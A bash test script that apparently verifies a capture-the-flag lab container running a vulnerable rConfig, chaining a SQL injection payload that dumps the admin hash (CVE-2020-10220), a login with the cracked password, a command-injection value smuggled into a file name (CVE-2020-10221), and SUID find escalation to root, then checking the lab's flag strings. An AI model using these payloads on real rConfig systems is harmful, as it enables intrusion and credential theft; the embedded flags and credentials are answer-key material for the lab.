#!/bin/bash
set -euo pipefail

BASE="https://127.0.0.1:18443"
COOKIE_FILE="${RUNNER_TEMP:-/tmp}/quackerjack-e2e-cookies.txt"
SQLI_RESPONSE="${RUNNER_TEMP:-/tmp}/quackerjack-sqli.html"
LOGIN_RESPONSE="${RUNNER_TEMP:-/tmp}/quackerjack-login.html"
RCE_RESPONSE="${RUNNER_TEMP:-/tmp}/quackerjack-rce.html"

# Unauthenticated SQL injection in the directly reachable commands.inc.php.
SQLI_URL="${BASE}/commands.inc.php?searchOption=contains&searchField=vuln&search=search&searchColumn=command%20UNION%20ALL%20SELECT%20(SELECT%20CONCAT(0x223E3C42523E5B50574E5D,username,0x3A,id,0x3A,password,0x5B50574E5D3C42523E)%20FROM%20rconfig.users+limit+0,1),NULL--"
curl -kfsS --max-time 15 "$SQLI_URL" -o "$SQLI_RESPONSE"
grep -Fq 'admin:1:dc40b85276a1f4d7cb35f154236aa1b2' "$SQLI_RESPONSE"
echo "PASS: unauthenticated CVE-2020-10220 exposes the seeded administrator hash"

python3 -c 'import hashlib,sys; assert hashlib.md5(b"abgrtyu").hexdigest() == "dc40b85276a1f4d7cb35f154236aa1b2"'
curl -kfsS -L --max-time 15 -c "$COOKIE_FILE" -b "$COOKIE_FILE" \
    -d 'user=admin&pass=abgrtyu&sublogin=1' \
    "$BASE/lib/crud/userprocess.php" -o "$LOGIN_RESPONSE"
curl -kfsS --max-time 10 -b "$COOKIE_FILE" \
    "$BASE/dashboard.php" -o "${RUNNER_TEMP:-/tmp}/quackerjack-e2e-dashboard.html"
grep -qi 'Dashboard' "${RUNNER_TEMP:-/tmp}/quackerjack-e2e-dashboard.html"
echo "PASS: cracked administrator credential authenticates to the original application"

# Command injection is deliberately exercised with a harmless id output file.
curl -ksS --max-time 15 -b "$COOKIE_FILE" \
    --data-urlencode 'fileName=ttp-e2e.yml;id>/tmp/ttp-e2e-rce;#' \
    --data-urlencode $'code=main:\n  name: E2E\n  desc: E2E' \
    "$BASE/lib/ajaxHandlers/ajaxAddTemplate.php" -o "$RCE_RESPONSE"

for attempt in $(seq 1 10); do
    if docker exec quackerjack-smoke test -s /tmp/ttp-e2e-rce; then
        break
    fi
    sleep 1
done
docker exec quackerjack-smoke grep -Fq 'uid=48(apache)' /tmp/ttp-e2e-rce
echo "PASS: authenticated CVE-2020-10221 command injection executes as apache"

USER_FLAG="$(docker exec --user apache quackerjack-smoke cat /home/rconfig/local.txt)"
test "$USER_FLAG" = "TTP{quackerjack_apache_foothold_84d2f6}"
echo "PASS: apache can read the User checkpoint"

ROOT_UID="$(docker exec --user apache quackerjack-smoke /usr/bin/find . -exec /bin/sh -p -c 'id -u' \; -quit)"
test "$ROOT_UID" = "0"
ROOT_FLAG="$(docker exec quackerjack-smoke cat /root/proof.txt)"
test "$ROOT_FLAG" = "TTP{quackerjack_find_suid_root_3b9e71}"
echo "PASS: SUID find preserves effective root and exposes the Root checkpoint"
